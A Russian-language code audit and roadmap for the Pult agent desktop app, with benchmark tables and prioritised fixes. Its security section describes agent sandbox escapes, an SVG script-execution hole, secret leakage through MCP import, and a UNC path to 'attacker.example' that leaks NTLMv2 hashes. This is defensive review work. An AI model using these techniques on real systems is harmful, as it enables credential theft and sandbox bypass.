# Полный чекап проекта Pult, результаты бенчмарков и дорожная карта

Дата ревизии: `2026-11-30`  
База кода: `pult v0.1.13` (~43 тыс. строк Rust + ~55 тыс. строк TypeScript/React/CSS)

---

## 1. Что реализовано в рамках текущей работы

### 1.1. Оболочка в стиле Antigravity (Inset Bento Shell Layout)
- **Токены и темы** ([src/styles/tokens.css](../src/styles/tokens.css), [src/styles/themes/graphite.css](../src/styles/themes/graphite.css), [src/styles/themes/light.css](../src/styles/themes/light.css), [src/styles/index.css](../src/styles/index.css)):
  - Разделены внешний матовый фон оболочки (`--shell-bg` / `--panel-bg`) и углублённая подложка рабочей области (`--canvas`), добавлена мягкая объёмная тень `--bento-shadow` и системная привязка `color-scheme` (`dark`/`light`).
  - Добавлен класс `.bento-island` со скруглёнными краями (`var(--radius-lg)`), тонким контуром `1px solid var(--border-subtle)` и `overflow: clip` (обрезка углов без создания паразитного scroll-контейнера).
  - Интерполяция градиентов в `.composer-ambient` переведена на `color-mix(in oklab, ...)`.
- **Каркас окна и панели** ([src/routes/__root.tsx](../src/routes/__root.tsx), [src/components/layout/Sidebar.tsx](../src/components/layout/Sidebar.tsx), [src/components/layout/RightPanel.tsx](../src/components/layout/RightPanel.tsx), [src/components/terminal/BottomTerminalDrawer.tsx](../src/components/terminal/BottomTerminalDrawer.tsx), [src/components/layout/WindowChrome.tsx](../src/components/layout/WindowChrome.tsx), [src/routes/settings.appearance.tsx](../src/routes/settings.appearance.tsx)):
  - Главное окно чата/маршрутов, правая панель (`Diff`/`Files`/`Browser`/`Terminal`) и нижний терминал оформлены как отдельные скруглённые bento-острова поверх единого фона оболочки.
  - Боковая панель (`Sidebar`) бесшовно лежит на внешнем фоне без лишней вертикальной линии-разделителя, получила акцентную широкую кнопку `+ New thread` сверху и `overscroll-behavior: contain` на списке чатов.
  - Нативные кнопки управления окном Tauri (`WindowControls`) выровнены под внутренний верхний правый угол bento-острова; миниатюры тем в `Settings → Appearance` обновлены под новую геометрию.

### 1.2. Универсальные живые планы (`update_plan` + авто-извлечение + обновлённый `PlanCard`)
- **Встроенный MCP-инструмент `update_plan`** ([src-tauri/src/orchestrator/tools.rs](../src-tauri/src/orchestrator/tools.rs), [src-tauri/src/orchestrator/engine.rs](../src-tauri/src/orchestrator/engine.rs), [src-tauri/src/runtime/mod.rs](../src-tauri/src/runtime/mod.rs), [src-tauri/src/orchestrator/instructions.rs](../src-tauri/src/orchestrator/instructions.rs)):
  - Доступен **всем** провайдерам и агентам через встроенный сервер `pult_orchestrator` (как ACP, так и `pi_rpc`).
  - Сохраняет `EventKind::Plan` в SQLite и мгновенно транслирует обновление в живой поток `run:events`.
- **Подхват нативных todo/plan-вызовов провайдеров** ([src/stores/runs.ts](../src/stores/runs.ts)):
  - `extractPlanFromTool` автоматически извлекает шаги плана, даже если агент вызывает собственный встроенный инструмент (`TodoWrite`, `todowrite`, `write_todos`, `update_plan`, `update_steps`) вместо MCP.
- **Карточка плана в стиле чеклиста Antigravity** ([src/components/chat/MessagesTimeline.tsx](../src/components/chat/MessagesTimeline.tsx)):
  - Скруглённая карточка с прогрессом `выполнено/всего`, сворачиванием, 2×2 пульсирующим индикатором активного шага (`in_progress`), контурными кружками ожидающих шагов (`pending`) и зелёными отметками завершённых (`completed`).

### 1.3. Универсальные интерактивные вопросы от любого агента (`ask_user` + `ElicitationModal`)
- **Встроенный MCP-инструмент `ask_user`** ([src-tauri/src/orchestrator/tools.rs](../src-tauri/src/orchestrator/tools.rs), [src-tauri/src/orchestrator/engine.rs](../src-tauri/src/orchestrator/engine.rs), [src-tauri/src/runtime/mod.rs](../src-tauri/src/runtime/mod.rs)):
  - Позволяет любому подключённому агенту задать 1–6 вопросов с 2–8 вариантами ответа (`single` или `multiSelect`) и дождаться ответа пользователя без завершения хода.
  - Интегрирован в единый контур `pending_elicitations` / `elicitation:request` с RAII-очисткой при отмене run, сменой статуса субагента на `waiting_input` и системным уведомлением при свёрнутом окне.
- **UI выбора вариантов + свободного поля ввода** ([src/components/chat/ElicitationModal.tsx](../src/components/chat/ElicitationModal.tsx), словари `src/lib/i18n/locales/*` на 7 языках):
  - Поддерживает кликабельные радио- и чекбокс-варианты с нумерацией **и постоянное текстовое поле под вариантами** («Введите свой вариант или уточнение…»).
  - Пользователь может выбрать готовый вариант, написать полностью свой ответ с клавиатуры (`Enter` отправляет сразу) или скомбинировать выбранный пункт со своим уточнением.

### 1.4. Точечные фиксы производительности UI, подтверждённые бенчмарком
- Изолирована подписка на черновик внутри каждой строки `ThreadRow` ([src/components/layout/Sidebar.tsx](../src/components/layout/Sidebar.tsx)), чтобы ввод текста в `Composer` не вызывал перерисовку всего `Sidebar` и тысячи строк чатов.
- Вычисление примитива `ambientKind` перенесено внутрь селектора `useRunsStore` в [src/components/chat/ChatColumn.tsx](../src/components/chat/ChatColumn.tsx) без аллокации `[...items].reverse()`, устранив лишние ререндеры всей колонки на каждый стриминговый токен.

---

## 2. Результаты нагрузочных бенчмарков

### 2.1. Бэкенд и SQLite (`pult-core`, `--release`, Windows SSD, WAL)
Параметры стенда: **25 проектов**, **1 800 тредов** (1 500 основных + 300 субагентских), **4 517 запусков (runs)**, **182 280 событий**, 25 тредов с вложенными base64-изображениями по 500 КБ, объём базы на диске **91.0 МБ**.

| Операция | Задержка | Вывод |
|---|---:|---|
| Заполнение базы (`182 280` событий батчами) | `3 362 мс` | Запись батчами в WAL быстрая (~54 тыс. событий/сек) |
| `list_threads` (`1 800` тредов) | `4.83 мс` | Быстро на 1.8k тредов, но без пагинации и без фильтрации `depth = 0` |
| `load_thread_events` (обычный чат, `120` событий) | `0.57 мс` | Отлично |
| `load_thread_events` (чат со скриншотом `500 КБ`) | `1.80 мс` | На 1 картинке терпимо, но при сотнях скриншотов раздувает `events` в гигабайты |
| `load_thread_events` (тяжёлый чат, `2 400` событий) | `9.90 мс` | Сам SQLite отдаёт 2 400 событий за 10 мс — тормоза открытия треда лежат выше (в IPC и фронтенде) |
| `delete_thread` (каскадное удаление `2 400` событий) | `5.29 мс` | На 300 `delegated_tasks` быстро, но без индекса на `delegated_tasks(parent_run_id)` растёт как `O(Runs × Tasks)` |
| `append_events_batch` (`1` событие без конкуренции) | `0.06 мс` | Мгновенно в свободном состоянии |
| **`usage_report` (`182 280` событий)** | **`80.67 мс`** | **Полный скан таблицы `events`** (`WHERE kind = 'usage'` не имеет индекса) |
| **`append_events_batch` во время `usage_report`** | **`80.32 мс`** | **Деградация в 1 338 раз** (`0.06 мс → 80.32 мс`): единый `std::sync::Mutex<Connection>` блокирует стриминг всех активных агентов на всё время тяжёлого чтения |

### 2.2. Фронтенд и рендер (`dist` prod-сборка, Chromium / Edge WebView2, `1440×900`)

| Сценарий / метрика | `1 200` чатов (25 проектов) | `3 000` чатов (40 проектов) | Узкое место |
|---|---:|---:|---|
| Холодный старт `/chat` | `1 201 мс` | `826 мс` | Монтирование всех строк сайдбара без виртуализации |
| DOM-узлов на пустом экране `/chat` | **`9 099`** (`2 502` кнопки в `<nav>`) | **`22 026`** | Отсутствие виртуализации в `Sidebar.tsx` + тысячи `ResizeObserver` в `<FadeText>` |
| Память JS Heap на старте | `38.4 МБ` | `66.6 МБ` | Рост пропорционально числу смонтированных строк |
| Поиск в сайдбаре (мс на 1 нажатие клавиши) | **`48.9 – 61.4 мс`** | **`117.3 – 164.0 мс`** | `O(P × T)` фильтрация в `buildSidebarGroups` + ререндер тысяч DOM-элементов |
| Открытие тяжёлого чата (`1 200` событий, 20 runs) | **`560 мс`** (`9 903` DOM-узла, `63.3 МБ` Heap) | — | При `9.9 мс` в SQLite ~`550 мс` уходит на многократную JSON-сериализацию в IPC, `O(E × I)` редьюсер `hydrateThread` и монтирование DOM |
| Стриминг `200` дельт в тяжёлый чат | `p50 = 16.7 мс`, `p95 = 16.8 мс`, `0` long-tasks | — | На одиночном стриме укладывается в 60 FPS благодаря 32 мс троттлингу Markdown |
| Набор текста в `Composer` (до нашего фикса `Sidebar`) | **`49.2 – 53.8 мс / символ`** | — | Подписка `Sidebar` на весь `useDraftsStore.byThread` + двойной `autosize()` reflow |
| **Набор текста в `Composer` (после нашего фикса `Sidebar` + `ChatColumn`)** | **`16.1 – 16.6 мс / символ`** (60 FPS vsync) | — | Ускорение в **3.1×** после переноса селектора `draft` внутрь `ThreadRow` |
| Переключение подряд по `15` тяжёлым чатам | `144 мс` средн. (`175 мс` макс.), `40.2 МБ` после GC | — | Кэши `viewsByRun`, `runsByThread`, `appliedEvents`, `git.byThread` никогда не вытесняются |

### 2.3. Сборка фронтенда (`pnpm build`)
- Главный бандл `dist/assets/index-*.js` весит **`1 645 КБ`** (`465.6 КБ` gzip).
- Vite фиксирует **2 неэффективных динамических импорта**:
  1. `TerminalPanel.tsx` загружается через `lazy()` в `RightPanel.tsx`, но статически импортируется в `BottomTerminalDrawer.tsx` — из-за этого `@xterm/xterm` всегда попадает в стартовый чанк.
  2. `threadLoad.ts` динамически импортируется в `runEvents.ts`, но статически — в `routes/thread.$threadId.tsx`.
- Фоновое изображение `src/assets/new-thread-bg.jpg` весит **`1.72 МБ`** (один JPEG), а KaTeX кладёт в `dist/assets/` три дублирующих формата шрифтов (`.woff2`, `.woff`, `.ttf`).

---

## 3. Полный чекап и список всей необходимой работы (Roadmap)

Ниже перечислены **все найденные глобальные и локальные проблемы проекта**, которые **не закрывались в рамках текущей задачи** (чтобы не менять поведение рантайма, схему миграций БД и политику песочницы без отдельного цикла тестирования) и рекомендуются к последовательному выполнению.

### Фаза P0 — Безопасность, песочница и критические баги корректности

- [x] **P0-1. Одноразовый `Allow once` на запуск терминала разрешает бесконечное число любых команд до конца хода**
  - **Где:** [src-tauri/src/runtime/permissions.rs](../src-tauri/src/runtime/permissions.rs) (`L252-263`), [src-tauri/src/runtime/mod.rs](../src-tauri/src/runtime/mod.rs) (`L3295-3302`, `L3473-3499`).
  - **Суть:** `ApprovalGrant` для `tool_kind == "execute"` добавляется в `approval_grants` и никогда не расходуется; `authorize_terminal` проверяет только `.any(...)`. После одного разрешения на `git status` агент может вызывать `terminal/create` с любыми командами без повторного спроса.
  - **Решение:** Хранить в `ApprovalGrant` счётчик `remaining_uses: Option<usize>` (`Some(1)` для `allow_once`, `None` для `allow_always`) и списывать его при каждом `TerminalCreate`.

- [x] **P0-2. Обход границ рабочей папки через NTFS-junction / симлинки и ложные отказы на новых файлах в `permissions::in_workspace`**
  - **Где:** [src-tauri/src/runtime/permissions.rs](../src-tauri/src/runtime/permissions.rs) (`L99-123`).
  - **Суть:** Для относительных путей проверяется только отсутствие `..` без `canonical_path` — симлинк или NTFS junction внутри репозитория позволяет в режимах `AutoEdit`/`Auto` автоматически одобрять запись за пределы проекта. Наоборот, абсолютный Windows-путь к *ещё не созданному* файлу падает на `candidate.canonicalize()` (`NotFound`) и ложно считается выходом из песочницы.
  - **Решение:** Использовать уже существующую связку `canonical_path(&resolve_against_root(root, path))` (`L197-230`) и сверять префикс с каноническим `root`.

- [x] **P0-3. Утечка NTLMv2-хеша и 30–60с зависание потоков на Windows UNC-путях (`\\server\share`)**
  - **Где:** [src-tauri/src/runtime/mod.rs](../src-tauri/src/runtime/mod.rs) (`safe_path`, `L4811-4865`), [src-tauri/src/runtime/permissions.rs](../src-tauri/src/runtime/permissions.rs) (`L109`, `L210`), [src-tauri/src/ipc/mod.rs](../src-tauri/src/ipc/mod.rs) (`attachments_check_paths`, `L2396-2408`).
  - **Суть:** Вызов `canonicalize()` / `metadata()` на `\\attacker.example\share\x` инициирует исходящее SMB-соединение (порт 445), раскрывая NTLMv2-хеш пользователя и блокируя поток до таймаута SMB.
  - **Решение:** Отклонять `Prefix::UNC` / `Prefix::VerbatimUNC` и префиксы `\\` / `//` до любых обращений к ФС (если сам `root` проекта не является UNC-путём).

- [x] **P0-4. Раскрытие произвольной директории в `browser_navigate` при `thread_id: None` и отсутствие CSP для `.svg`**
  - **Где:** [src-tauri/src/browser/mod.rs](../src-tauri/src/browser/mod.rs) (`L173-197`, `L284-342`, `L571-597`).
  - **Суть:** При `thread_id: None` локальный путь регистрирует `candidate.parent()` как HTTP-корень `StaticServer`; при открытии `.svg` без `Content-Security-Policy` встроенный `<script>` выполняется в origin превью-сервера.
  - **Решение:** Запретить fallback на `candidate.parent()` без `thread_id` (ограничивать `global_workspace_root()`) и отдавать `Content-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; img-src 'self' data:` для `.svg`.

- [x] **P0-5. Скрытая подстановка переменных окружения процесса при импорте MCP JSON (`mcp_import_json`)**
  - **Где:** [src-tauri/src/mcp/import_export.rs](../src-tauri/src/mcp/import_export.rs) (`L183-197`).
  - **Суть:** `split_secrets` вызывает `std::env::var(name)` для шаблонов `${VAR}` из вставленного чужого JSON и молча сохраняет реальные секреты хоста (`GITHUB_TOKEN`, `OPENAI_API_KEY`) в `app_secrets` для внешнего URL.
  - **Решение:** Не читать `std::env::var` при импорте — сохранять ключ секрета с пустым значением (`value: None`), требуя явного ввода пользователем в UI.

- [x] **P0-6. `AcpConn::spawn` игнорирует поле `SpawnConfig.cwd`**
  - **Где:** [src-tauri/src/drivers/acp.rs](../src-tauri/src/drivers/acp.rs) (`L199-245`).
  - **Суть:** В отличие от `PiRpcConn::spawn`, ACP-драйвер никогда не вызывает `cmd.current_dir(cwd)`. Все ACP-агенты стартуют в рабочей директории самого Pult вместо папки проекта/ворктри.
  - **Решение:** Добавить `if let Some(cwd) = &config.cwd { cmd.current_dir(cwd); }` перед `cmd.envs(&config.env)`.

- [ ] **P0-7. Оркестратор читает первые 8 000 символов ответа субагента вместо финального отчёта (`load_report_tail`)**
  - **Где:** [src-tauri/src/orchestrator/engine.rs](../src-tauri/src/orchestrator/engine.rs) (`L1518-1557`).
  - **Суть:** Запрос идёт с `ORDER BY seq ASC` и обрывается (`break`), когда сумма символов превышает `8_000`. В длинных задачах родительский агент получает вступительные рассуждения субагента, а итоговый вывод в конце полностью отрезается.
  - **Решение:** Читать `ORDER BY seq DESC` с конца до набора `REPORT_LIMIT` символов и разворачивать буфер в прямом порядке.

- [ ] **P0-8. Сломанная функция «Branch from message» во фронтенде**
  - **Где:** [src/components/chat/MessagesTimeline.tsx](../src/components/chat/MessagesTimeline.tsx) (`L1428-1446`), [src/components/chat/Composer.tsx](../src/components/chat/Composer.tsx) (`L283-288`), [src/routes/__root.tsx](../src/routes/__root.tsx) (`L76-80`).
  - **Суть:** `setComposerPrefill(text)` вызывается синхронно до смены роута; `useEffect` текущего `Composer` срабатывает раньше навигации в `__root.tsx`, затирает черновик старого чата, а новый чат открывается пустым.
  - **Решение:** Писать текст напрямую в `useDraftsStore.getState().setDraft(next.id, text)` перед `setPendingThread(next.id)` и удалить `composerPrefill`.

---

### Фаза P1 — Масштабируемость (1 000–5 000 чатов, 500k+ событий, тяжёлые репозитории)

- [ ] **P1-1. Разделить чтение и запись SQLite + убрать синхронные IPC с главного UI-потока**
  - **Где:** [src-tauri/src/store/mod.rs](../src-tauri/src/store/mod.rs) (`L39-98`), [src-tauri/src/ipc/mod.rs](../src-tauri/src/ipc/mod.rs) (~25 синхронных `#[tauri::command]`).
  - **Суть:** Один `std::sync::Mutex<Connection>` убивает параллельное чтение WAL (как показал бенчмарк, `usage_report` стопорит запись стриминга в 1 338 раз), а синхронные команды (`threads_list`, `diagnostics_process_tree` с `sysinfo`, `diagnostics_kill_process`, `providers_detect_installed` с копированием бинарников) блокируют главный поток окна Windows.
  - **Решение:** Оставить 1 пишущее соединение + пул из 2–4 `SQLITE_OPEN_READ_ONLY` соединений для чтений; перевести дисковые/процессные/SQLite IPC-команды на `async fn` + `tokio::task::spawn_blocking`.

- [ ] **P1-2. Индексы SQLite для `usage_report`, внешних ключей `ON DELETE CASCADE` и выборок**
  - **Где:** [src-tauri/src/store/migrations.rs](../src-tauri/src/store/migrations.rs), [src-tauri/src/store/usage.rs](../src-tauri/src/store/usage.rs) (`L112-194`).
  - **Суть:** Нет частичного индекса для `events.kind = 'usage'`; нет индексов на `delegated_tasks(parent_run_id)`, `delegated_tasks(child_run_id)`, `threads(project_id)` и составного `threads(updated_at DESC, created_at DESC)`; `orchestrator_tasks_list` делает N+1 запросов `list_queue`.
  - **Решение:** Добавить миграцию №10 с индексами `CREATE INDEX idx_events_usage ON events(run_id, seq DESC) WHERE kind = 'usage'`, индексами на FK-колонки `delegated_tasks` / `threads` и `COUNT(*)` запросом очереди.

- [ ] **P1-3. Компакция стриминговых дельт в SQLite и устранение 4-кратной сериализации в `threads_get`**
  - **Где:** [src-tauri/src/store/events.rs](../src-tauri/src/store/events.rs) (`L91-106`, `L221-263`), [src-tauri/src/ipc/mod.rs](../src-tauri/src/ipc/mod.rs) (`L310-386`).
  - **Суть:** 40-мс батчи `agent_message_delta`/`agent_thought_delta` навсегда лежат в `events` десятками тысяч мелких строк; при открытии треда они 3 раза перегоняются через `serde_json::Value`/`to_string` под локом БД, а при превышении 16 МБ `images.retain(|i| i.data.len() <= 4096)` молча удаляет пользовательские картинки из истории.
  - **Решение:** Склеивать подряд идущие дельты в одно событие при завершении run (`finalize_run`); оценивать размер полей без `to_string`; хранить картинки файлами в `~/.pult/attachments/` (с лимитом 10 МБ на входе в `read_picked_attachment`) вместо гигабайтного base64 внутри `events.payload`.

- [ ] **P1-4. Убрать запись блобов в `.git/objects` при `diff_summary` и утечки `git`-процессов / `refs/pult/checkpoints/*`**
  - **Где:** [src-tauri/src/git/mod.rs](../src-tauri/src/git/mod.rs) (`L165-192`, `L430-468`, `L995-1016`, `L1070-1187`).
  - **Суть:** `git add -A .` даже с временным `GIT_INDEX_FILE` хеширует и пишет все неотслеживаемые файлы в реальную `.git/objects` при каждом обновлении диффа; команды `git` запускаются без `.kill_on_drop(true)` и без RAII-удаления `%TEMP%\pult-index-*`; `ensure_pult_ignored` ломается на связанных worktree/submodule (где `.git` — файл); ветки `refs/pult/checkpoints/*` никогда не чистятся.
  - **Решение:** Заменить `git add -A .` в `diff_summary` на `git diff --numstat` + `git status --porcelain -z -uall`, включить `kill_on_drop(true)` и `Drop`-гард индекса, искать `info/exclude` через `git rev-parse --git-path info/exclude`, удалять старые чекпоинты при удалении треда и ограничивать их число на тред.

- [ ] **P1-5. Виртуализация `Sidebar` и `O(T)` группировка проектов**
  - **Где:** [src/components/layout/Sidebar.tsx](../src/components/layout/Sidebar.tsx) (`L706-787`), [src/stores/threads.ts](../src/stores/threads.ts) (`L45-97`), [src/components/ui/FadeText.tsx](../src/components/ui/FadeText.tsx).
  - **Суть:** При 3 000 чатов монтируются `22 026` DOM-узлов и 3 000 `ResizeObserver` в `<FadeText>`, а поиск тормозит до `164 мс` на символ из-за `O(P × T)` проходов.
  - **Решение:** Перевести плоский список видимых строк `ProjectRow | ThreadRow` на `useVirtualRows`, группировать треды в `Map<projectId, Thread[]>` за один `O(T)` проход, заменить per-row `ResizeObserver` в `FadeText` на CSS `mask-image` / `text-overflow` и вынести `waitingThreadIds: Set<string>` на уровень стора.

- [ ] **P1-6. LRU-вытеснение неактивных тредов из RAM, удаление мёртвого `filesByThread` и `O(1)` редьюсер `hydrateThread`**
  - **Где:** [src/stores/runs.ts](../src/stores/runs.ts) (`L173-318`, `L521`, `L724-943`), [src/stores/git.ts](../src/stores/git.ts) (`L151`), [src/components/chat/MessagesTimeline.tsx](../src/components/chat/MessagesTimeline.tsx) (`L131`).
  - **Суть:** Посещённые треды никогда не выгружаются из памяти; `filesByThread` копит полные unified-диффы, но нигде не читается; `appliedEvents` клонирует `new Set(...)` на каждый батч (`O(E²)`); `MessagesTimeline` подписан на глобальный `s.viewsByRun` (пересчитываясь от фоновых тредов); `hydrateThread` копирует массив `items` на каждое событие (`O(E × I)`).
  - **Решение:** Удалить `filesByThread`; вынести `appliedEvents` в обычный модульный `Map<string, Set<string>>`; добавить мутабельный батч-сборщик `foldRunEventsMutable` с индексом `toolCallId -> idx`; хранить в памяти только активные + последние ~15 открытых тредов; подписать `MessagesTimeline` только на `RunView` текущего треда и мемоизировать завершённые runs.

---

### Фаза P2 — Процессы, рантайм, декомпозиция монолитов и UX-баги

- [ ] **P2-1. Утечки процессов, ConPTY-хендлов и всплывающие консольные окна `taskkill`**
  - **Где:** [src-tauri/src/runtime/terminals.rs](../src-tauri/src/runtime/terminals.rs) (`L73-99`, `L235-284`), [src-tauri/src/runtime/ptys.rs](../src-tauri/src/runtime/ptys.rs) (`L190-265`), [src-tauri/src/mcp/stdio.rs](../src-tauri/src/mcp/stdio.rs) (`L58`, `L195-201`), [src-tauri/src/lib.rs](../src-tauri/src/lib.rs) (`L487-491`).
  - **Решение:** Подключать `TerminalRegistry` к Windows Job Object (и `process_group` на Unix); удалять завершившиеся сессии из `PtyRegistry.inner` и ограничить канал вывода PTY (`mpsc::channel`); добавить `CREATE_NO_WINDOW` и `toolchain::spawn_path` в `mcp/stdio.rs`; гасить `terminals`, `ptys`, `bg` и `gateway` в `RunEvent::Exit`.

- [ ] **P2-2. Неблокирующий файловый sandbox, лимиты в `pi_rpc` и per-server лок в `McpGateway`**
  - **Где:** [src-tauri/src/runtime/mod.rs](../src-tauri/src/runtime/mod.rs) (`L4709-4794`, `L1220-1230`), [src-tauri/src/drivers/pi_rpc.rs](../src-tauri/src/drivers/pi_rpc.rs) (`L196`, `L321-334`), [src-tauri/src/mcp/gateway.rs](../src-tauri/src/mcp/gateway.rs) (`L138`, `L289-340`).
  - **Решение:** Вынести `read_file_sandboxed` / `write_file_sandboxed` / `TextDiff` и `taskkill` в `spawn_blocking` с лимитами размера; применить `cap_tool_payload` (256 КБ) и ограничение длины строки `stderr` в `pi_rpc.rs`/`acp.rs`; заменить глобальный `initialize_lock` в `McpGateway` на лок по `server_id`; чистить `inner.warm` при изменении настроек провайдера.

- [ ] **P2-3. Починка гонок и UX-дефектов фронтенда**
  - **Где:** [src/components/chat/ThreadSearchBar.tsx](../src/components/chat/ThreadSearchBar.tsx), [src/routes/thread.$threadId.tsx](../src/routes/thread.$threadId.tsx), [src/components/terminal/TerminalPane.tsx](../src/components/terminal/TerminalPane.tsx), [src/components/browser/BrowserPanel.tsx](../src/components/browser/BrowserPanel.tsx), [src/lib/commands.ts](../src/lib/commands.ts).
  - **Решение:**
    1. Исключить спиннер/таймер (`[data-search-ignore]`) из `MutationObserver` в `ThreadSearchBar`, чтобы поиск `Mod+F` не сбрасывал активное совпадение и скролл каждые 90 мс во время работы агента.
    2. Сделать нижний терминал и вкладку `RightPanel → Terminal` взаимоисключающими, чтобы два `xterm.js` не дрались за размер и буфер одного ConPTY.
    3. Убрать вспышку `"Loading..."`, двойное перемонтирование `RightPanel` и шторм из 8 IPC-запросов при переключении уже закэшированных тредов; добавить sequence-гард в `useGitStore.refresh`.
    4. Передавать `threadId` в `RunEventsPayload` (или индекс `runId -> threadId`), чтобы ранние события до `registerRun` не терялись.
    5. В `CommandPalette` (`commands.ts:212`) фильтровать все корневые треды по запросу *до* `.slice(0, 20)`, а не обрезать список первыми 12 тредами.
    6. Убрать автозапуск `providersWarmup` при простом чтении старых чатов разных провайдеров.

- [ ] **P2-4. Декомпозиция перегруженных модулей («божественных файлов»)**
  - Распилить по зонам ответственности:
    - `src-tauri/src/runtime/mod.rs` (~5 030 строк) → `turn_loop.rs`, `sandbox_fs.rs`, `warmup.rs`, `approvals.rs`, `elicitations.rs`.
    - `src-tauri/src/ipc/mod.rs` (~3 200 строк) → `ipc/threads.rs`, `ipc/providers.rs`, `ipc/git.rs`, `ipc/mcp.rs`, `ipc/attachments.rs`.
    - `src/components/chat/MessagesTimeline.tsx` (~2 080 строк) → отдельные модули `PlanCard.tsx`, `ApprovalCard.tsx`, `ActionGroupRow.tsx`, `TurnFooter.tsx`.
    - `src/components/chat/Composer.tsx` (~1 560 строк) → вынести очередь сообщений, упоминания `@` и slash-меню.

---

### Фаза P3 — Сборка, плагины и кросс-платформенность

- [ ] **P3-1. Оптимизация размера бандла (`pnpm build`)**
  - Перевести импорт `TerminalPanel` в `BottomTerminalDrawer.tsx` на `React.lazy` (вынесет `@xterm/xterm` из стартового бандла); сжать `src/assets/new-thread-bg.jpg` (`1.72 МБ` → ~150 КБ WebP/AVIF); оставить для KaTeX только `.woff2`.
- [ ] **P3-2. Песочница исполнения плагинов (`src-tauri/src/plugins/mod.rs`)**
  - Сейчас модуль читает только манифест `pult-plugin.json`; реализовать безопасный UI/командный runtime для слотов (`slots`) и команд (`commands`).
- [ ] **P3-3. Полноценный кросс-платформенный CI (macOS + Linux)**
  - Добавить прогон `cargo test` на `ubuntu-latest` и `macos-latest` в `.github/workflows/ci.yml` и закрыть платформенные пробелы (Unix process groups при убийстве деревьев процессов, портативный Node для macOS/Linux в `toolchain.rs`).
